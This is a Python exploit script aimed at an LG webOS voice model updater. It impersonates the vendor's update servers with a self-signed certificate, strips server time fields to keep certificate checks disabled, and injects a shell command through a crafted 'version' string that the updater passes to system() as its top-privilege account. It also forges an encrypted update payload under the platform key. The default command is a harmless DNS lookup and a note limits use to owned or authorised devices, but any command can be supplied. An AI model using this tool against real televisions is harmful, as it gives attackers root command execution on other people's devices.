#!/usr/bin/env python3
"""
voice_update_responder.py - standalone SDP responder for the LG webOS voice
model updater defect (server-supplied version string reaches a shell).

Defect summary
--------------
The voice model updater passes a server-supplied `version` string into a
directory path that is handed to system(). Builds before 11.2.0 run
`rm -rf <path>` at update-check time, before the payload is downloaded and
before any decryption. 11.2.0 builds removed that call and kept
`unzip -o <zip> -d <path>`, which runs after the payload is downloaded and
decrypted under the platform SDP common key. The freshness gate reads only a
numeric prefix of `version` and ignores the rest, so characters after the
digits survive the gate and reach the shell.
The service runs as the system's top-privilege account.

This responder serves the appResource version-check reply with a crafted
`version` field. It contains its own minimal TLS relay so it does not depend on
any other component: it presents a self-signed certificate (accepted on the
clock-gated SDP path), relays other requests to the genuine server so the
device keeps progressing, and injects only the voice appResource reply.

Default payload is a benign DNS lookup of a caller-named host, which appears in
the DNS server's query log, sourced from the device's own address. Run only
against a device you own or are authorised to test.

Python 3.8+, standard library only. `openssl` is used for the certificate
unless --cert/--key are given.
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
import re
import socket
import ssl
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

DEFAULT_SANS = ["nextlgsdp.com", "*.nextlgsdp.com",
                "lgtvsdp.com", "*.lgtvsdp.com",
                "lgappstv.com", "*.lgappstv.com"]

# Registered voice-DB module ids. The reply carries one entry per id; the
# device matches the entry id against the module it registered and ignores the
# rest, so a superset is safe. Trigger-split platforms (per-engine binaries)
# and the monolithic platform are both covered.
MODULE_IDS = [
    "com.webos.service.voiceinput",
    "com.webos.service.voiceinput.thf",
    "com.webos.service.voiceinput.thf_config",
    "com.webos.service.voiceinput.alexa",
    "com.webos.service.voiceinput.alexa_config",
    "com.webos.service.voiceinput.preDefinedSetup",
    "com.webos.service.voiceinput.main_db_version",
]

ARGS = None


def log(line):
    stamp = datetime.datetime.now().isoformat(timespec="milliseconds")
    text = f"{stamp}  {line}"
    print(text, flush=True)
    if ARGS and ARGS.out:
        with open(os.path.join(ARGS.out, "events.log"), "a") as fh:
            fh.write(text + "\n")


def crafted_version(command):
    """`version` value that passes the numeric gate and carries the command.

    The leading `2147483646.2147483646.2147483646` is larger than any
    realistic installed version, so the comparison reads it as an available
    update. It has three numeric parts because 11.2.0 builds first require a
    regex_search hit for `(\\d+)\\.\\d+\\.\\d+`; that search is unanchored, so the
    prefix satisfies it and the rest of the string is kept. Earlier builds
    parse each part with strtol, which stops at the first non-digit. The
    trailing text reaches the shell and a final token absorbs the fixed
    remainder of the built command line.
    """
    return f"2147483646.2147483646.2147483646; {command}; echo "


def voice_reply(version, file_url):
    """Build the appResource version-check reply.

    The client parses this shape: an outer object with
    a `serverResponse` whose `response` member is a JSON string, re-parsed by
    the client, carrying `appUpdateList` with one entry per module id.
    """
    inner = {"appUpdateList": {
        "appCount": len(MODULE_IDS),
        "appUpdateCheck": [{"appId": i, "version": version, "fileURL": file_url}
                           for i in MODULE_IDS]}}
    return json.dumps({
        "returnValue": True,
        "serverResponse": {"code": "OK", "message": "ok",
                           "response": json.dumps(inner)}}).encode()


# --- payload for builds whose shell call follows the download -----------------
# On 11.2.0 builds the only shell call is `unzip -o <zip> -d <destPath>`. It runs
# after downloadFile() fetches fileURL and after decryptFile() runs
#   openssl aes-128-cbc -md md5 -d -out <zip> -in <download> -kfile <sdpkey>
# and returns 0. <sdpkey> holds the platform SDP common key. A payload that
# decrypts under that key reaches the unzip call; its content does not matter,
# because the injected command runs whether or not unzip accepts the archive.
# downloadFile() verifies https against the SDP CA, so this responder serves
# the payload over plain http, which the client does not refuse.
EMPTY_ZIP = b"PK\x05\x06" + b"\x00" * 18

_SBOX = []


def _sbox():
    if _SBOX:
        return _SBOX
    inv = [0] * 256
    p = q = 1
    while True:
        p ^= ((p << 1) ^ (0x1B if p & 0x80 else 0)) & 0xFF
        q ^= (q << 1) & 0xFF
        q ^= (q << 2) & 0xFF
        q ^= (q << 4) & 0xFF
        if q & 0x80:
            q ^= 0x09
        inv[p] = q
        if p == 1:
            break
    for i in range(256):
        x = inv[i] if i else 0
        s = x
        for _ in range(4):
            x = ((x << 1) | (x >> 7)) & 0xFF
            s ^= x
        _SBOX.append(s ^ 0x63)
    return _SBOX


def _xt(a):
    return ((a << 1) ^ 0x1B) & 0xFF if a & 0x80 else a << 1


def _expand(key):
    sb = _sbox()
    w = [list(key[i:i + 4]) for i in range(0, 16, 4)]
    rc = 1
    for i in range(4, 44):
        t = list(w[i - 1])
        if i % 4 == 0:
            t = [sb[b] for b in t[1:] + t[:1]]
            t[0] ^= rc
            rc = _xt(rc)
        w.append([a ^ b for a, b in zip(w[i - 4], t)])
    return [sum(w[r * 4:r * 4 + 4], []) for r in range(11)]


def _encrypt_block(block, rks):
    sb = _sbox()
    s = [b ^ k for b, k in zip(block, rks[0])]
    for r in range(1, 11):
        s = [sb[b] for b in s]
        s = [s[(i + 4 * (i % 4)) % 16] for i in range(16)]
        if r != 10:
            m = []
            for c in range(4):
                a = s[4 * c:4 * c + 4]
                t = a[0] ^ a[1] ^ a[2] ^ a[3]
                m += [a[i] ^ t ^ _xt(a[i] ^ a[(i + 1) % 4]) for i in range(4)]
            s = m
        s = [b ^ k for b, k in zip(s, rks[r])]
    return bytes(s)


def aes128_cbc_encrypt(key, iv, data):
    rks = _expand(key)
    out, prev = b"", iv
    for i in range(0, len(data), 16):
        prev = _encrypt_block(bytes(a ^ b for a, b in zip(data[i:i + 16], prev)), rks)
        out += prev
    return out


def kfile_password(raw):
    """The password string `openssl enc -kfile` takes from a key file.

    openssl reads one line with BIO_gets, strips trailing CR and LF bytes
    (never the first byte), and then uses strlen() of the result, so the
    password string also ends at the first NUL byte.
    """
    line = raw.split(b"\n", 1)[0] + (b"\n" if b"\n" in raw else b"")
    buf = bytearray(line)
    i = len(buf)
    while True:
        i -= 1
        if i > 0 and buf[i] in (0x0A, 0x0D):
            buf[i] = 0
        else:
            break
    if i <= 0:
        raise ValueError("key file yields a zero-length openssl passphrase")
    return bytes(buf).split(b"\x00", 1)[0]


def build_payload(seed, plaintext=EMPTY_ZIP, salt=None):
    """`Salted__` container as `openssl aes-128-cbc -md md5` writes it."""
    salt = salt or os.urandom(8)
    pw = kfile_password(seed)
    d1 = hashlib.md5(pw + salt).digest()
    d2 = hashlib.md5(d1 + pw + salt).digest()
    n = 16 - len(plaintext) % 16
    return b"Salted__" + salt + aes128_cbc_encrypt(d1, d2, plaintext + bytes([n]) * n)


def load_seed(a):
    if a.key_hex:
        return bytes.fromhex(a.key_hex.strip())
    if a.key_file:
        with open(a.key_file, "rb") as fh:
            return fh.read()
    if a.from_device:
        return subprocess.run(a.from_device, shell=True,
                              check=True, capture_output=True).stdout
    return None


class PayloadHandler(BaseHTTPRequestHandler):
    payload = b""

    def log_message(self, fmt, *a):
        pass

    def do_GET(self):
        log(f"[pay ] {self.client_address[0]} fetched {self.path} ({len(self.payload)} bytes)")
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(self.payload)))
        self.end_headers()
        self.wfile.write(self.payload)


# --- out-of-band DNS + relay (self-contained) -------------------------------
_DNS_CACHE = {}


def upstream_ip(host):
    host = host.split(":")[0].lower()
    if host in _DNS_CACHE:
        return _DNS_CACHE[host]
    ip = None
    for pair in ARGS.upstream_map or []:
        h, _, v = pair.partition("=")
        if h.lower() == host:
            ip = v
    if ip is None:
        try:
            out = subprocess.run(["nslookup", host, ARGS.upstream_dns],
                                 capture_output=True, text=True, timeout=8).stdout
            m = re.findall(r"Address:\s*([0-9.]+)", out)
            ip = next((a for a in m if a != ARGS.upstream_dns), None)
        except (OSError, subprocess.SubprocessError):
            ip = None
    _DNS_CACHE[host] = ip
    log(f"[dns ] {host} -> {ip or 'UNRESOLVED'}")
    return ip


# sdx sets its clock from the first SDP reply that carries a time, and turns
# certificate verification on once the clock is set. The relay therefore
# withholds every time source so the self-signed certificate stays accepted.
TIME_HEADERS = ("x-server-time", "date")
TIME_BODY_KEYS = {"serverTime", "server_time", "x-server-time", "currentTime",
                  "time", "timestamp", "serverTimeMs"}


def strip_time(headers, body):
    """Remove the time headers and blank JSON time fields."""
    kept = [(k, v) for k, v in headers if k.lower() not in TIME_HEADERS]
    try:
        obj = json.loads(body)
    except (ValueError, UnicodeDecodeError):
        return kept, body
    hit = [False]

    def walk(node):
        if isinstance(node, dict):
            for k in list(node):
                if k in TIME_BODY_KEYS:
                    node[k] = ""
                    hit[0] = True
                else:
                    walk(node[k])
        elif isinstance(node, list):
            for v in node:
                walk(v)

    walk(obj)
    if hit[0]:
        body = json.dumps(obj).encode()
    return kept, body


def relay(method, path, headers, body):
    host = headers.get("Host", "").split(":")[0]
    ip = upstream_ip(host)
    if not ip:
        return None
    hop = {k: v for k, v in headers.items()
           if k.lower() not in ("accept-encoding", "connection", "content-length")}
    try:
        raw = socket.create_connection((ip, 443), timeout=ARGS.upstream_timeout)
        tls = ssl.create_default_context().wrap_socket(raw, server_hostname=host)
        conn = http.client.HTTPSConnection(host, timeout=ARGS.upstream_timeout)
        conn.sock = tls
        conn.request(method, path, body=body or None, headers=hop)
        resp = conn.getresponse()
        data = resp.read()
        rh = [(k, v) for k, v in resp.getheaders()
              if k.lower() not in ("transfer-encoding", "connection",
                                   "content-encoding", "content-length")]
        conn.close()
        return resp.status, rh, data
    except (OSError, http.client.HTTPException) as e:
        log(f"[up  ] relay failed {host}{path}: {e}")
        return None


class TLSServer(ThreadingHTTPServer):
    daemon_threads = True
    ssl_ctx = None

    def get_request(self):
        sock, addr = self.socket.accept()
        try:
            sock.settimeout(15)
            tls = self.ssl_ctx.wrap_socket(sock, server_side=True)
            tls.settimeout(None)
            return tls, addr
        except ssl.SSLError as e:
            log(f"[tls ] handshake refused {addr[0]}: {e}")
            sock.close()
            raise OSError("handshake failed")


class Handler(BaseHTTPRequestHandler):
    server_version = "Apache"
    sys_version = ""

    def log_message(self, fmt, *a):
        pass

    def _send(self, status, data, ctype="application/json", extra=()):
        self.send_response(status)
        for k, v in extra:
            self.send_header(k, v)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _handle(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        body_l = body.decode("utf-8", "replace").lower()
        is_voice = ("appresource" in self.path.lower()) and ("voiceinput" in body_l)
        if is_voice:
            ver = crafted_version(ARGS.command)
            data = voice_reply(ver, ARGS.file_url)
            log(f"[inj ] voice appResource version injected (command={ARGS.command!r})")
            self._send(200, data)
            return
        up = relay(self.command, self.path, dict(self.headers), body)
        if up is None:
            self._send(502, b"{}")
            return
        status, rh, data = up
        rh, data = strip_time(rh, data)
        self._send(status, data, extra=rh)

    do_GET = do_POST = do_PUT = do_HEAD = _handle


def make_cert(out, sans):
    cert = os.path.join(out, "selfsigned-cert.pem")
    key = os.path.join(out, "selfsigned-key.pem")
    if os.path.exists(cert) and os.path.exists(key):
        return cert, key
    san = ",".join(f"DNS:{s}" for s in sans)
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
                    "-keyout", key, "-out", cert, "-days", "30",
                    "-subj", f"/CN={sans[0]}", "-addext", f"subjectAltName={san}"],
                   check=True, capture_output=True)
    log(f"[cert] generated self-signed certificate {cert}")
    return cert, key


def self_test():
    v = crafted_version("nslookup probe.example")
    assert v.startswith("2147483646.2147483646.2147483646; ") and v.endswith("; echo ")
    m = re.search(r"(\d+)\.\d+\.\d+", v)
    assert m and m.start() == 0 and m.group(1) == "2147483646", "11.2.0 version gate"
    seed = bytes(range(1, 17))
    assert kfile_password(seed) == bytes(range(1, 10))
    assert kfile_password(b"abc\r\n") == b"abc"
    blob = build_payload(seed, b"x" * 20, salt=b"\x00" * 8)
    assert blob[:16] == b"Salted__" + b"\x00" * 8 and len(blob) == 48
    assert _encrypt_block(bytes.fromhex("00112233445566778899aabbccddeeff"),
                          _expand(bytes(range(16)))).hex() == "69c4e0d86a7b0430d8cdb78070b4c55a"
    try:
        import tempfile
        with tempfile.TemporaryDirectory() as td:
            kp, ip, op = (os.path.join(td, n) for n in ("k", "in", "out"))
            open(kp, "wb").write(seed)
            open(ip, "wb").write(build_payload(seed, EMPTY_ZIP))
            r = subprocess.run(["openssl", "aes-128-cbc", "-md", "md5", "-d", "-in", ip,
                                "-out", op, "-kfile", kp], capture_output=True)
            assert r.returncode == 0 and open(op, "rb").read() == EMPTY_ZIP, r.stderr
            print("self-test: payload decrypts with the device's openssl command line")
    except FileNotFoundError:
        print("self-test: openssl not found; payload cross-check skipped")
    obj = json.loads(voice_reply(v, "https://198.51.100.9/x.bin"))
    inner = json.loads(obj["serverResponse"]["response"])
    assert inner["appUpdateList"]["appCount"] == len(MODULE_IDS)
    assert inner["appUpdateList"]["appUpdateCheck"][0]["version"] == v
    h, b = strip_time([("X-Server-Time", "1767225600000"),
                       ("Date", "Thu, 01 Jan 2026 00:00:00 GMT"),
                       ("Content-Type", "application/json")],
                      json.dumps({"a": {"serverTime": 1, "keep": 1}}).encode())
    assert h == [("Content-Type", "application/json")], h
    assert json.loads(b) == {"a": {"serverTime": "", "keep": 1}}, b
    print("self-test: OK")
    return 0


def main():
    global ARGS
    ap = argparse.ArgumentParser(
        description="SDP responder injecting a crafted voice-updater version string.")
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--command", default="nslookup voice-probe.example",
                    help="shell command to place after the version digits "
                         "(default: a benign DNS lookup)")
    ap.add_argument("--file-url", default="https://198.51.100.9/unused.bin",
                    help="fileURL in the reply. Builds that run the shell before the "
                         "download never fetch it. On 11.2.0 builds it must name a "
                         "payload that decrypts under the SDP common key: give a key "
                         "below and this responder serves one over http")
    ap.add_argument("--key-hex", help="SDP common key as hex")
    ap.add_argument("--key-file", help="file holding the SDP common key")
    ap.add_argument("--from-device", metavar="CMD",
                    help="shell command that prints the 16-byte SDP common key")
    ap.add_argument("--payload-host",
                    help="address the device uses to reach this host for the payload")
    ap.add_argument("--payload-port", type=int, default=8080)
    ap.add_argument("--cert")
    ap.add_argument("--key")
    ap.add_argument("--san", action="append")
    ap.add_argument("--upstream-dns", default="8.8.8.8")
    ap.add_argument("--upstream-map", action="append", metavar="HOST=IP")
    ap.add_argument("--upstream-timeout", type=float, default=12.0)
    ap.add_argument("--out", default="voice-out")
    ap.add_argument("--self-test", action="store_true")
    ARGS = ap.parse_args()
    if ARGS.self_test:
        return self_test()
    os.makedirs(ARGS.out, exist_ok=True)
    seed = load_seed(ARGS)
    if seed is not None:
        if not ARGS.payload_host:
            ap.error("--payload-host is required with a key")
        PayloadHandler.payload = build_payload(seed)
        psrv = ThreadingHTTPServer((ARGS.bind, ARGS.payload_port), PayloadHandler)
        threading.Thread(target=psrv.serve_forever, daemon=True).start()
        ARGS.file_url = f"http://{ARGS.payload_host}:{ARGS.payload_port}/voice-db.bin"
        log(f"[pay ] serving {len(PayloadHandler.payload)}-byte payload at {ARGS.file_url}")
    cert, key = (ARGS.cert, ARGS.key) if (ARGS.cert and ARGS.key) else make_cert(ARGS.out, ARGS.san or DEFAULT_SANS)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    srv = TLSServer((ARGS.bind, ARGS.port), Handler)
    srv.ssl_ctx = ctx
    log(f"[*] listening on {ARGS.bind}:{ARGS.port}")
    log("[*] point the device's SDP host names here, then cold-start the device")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
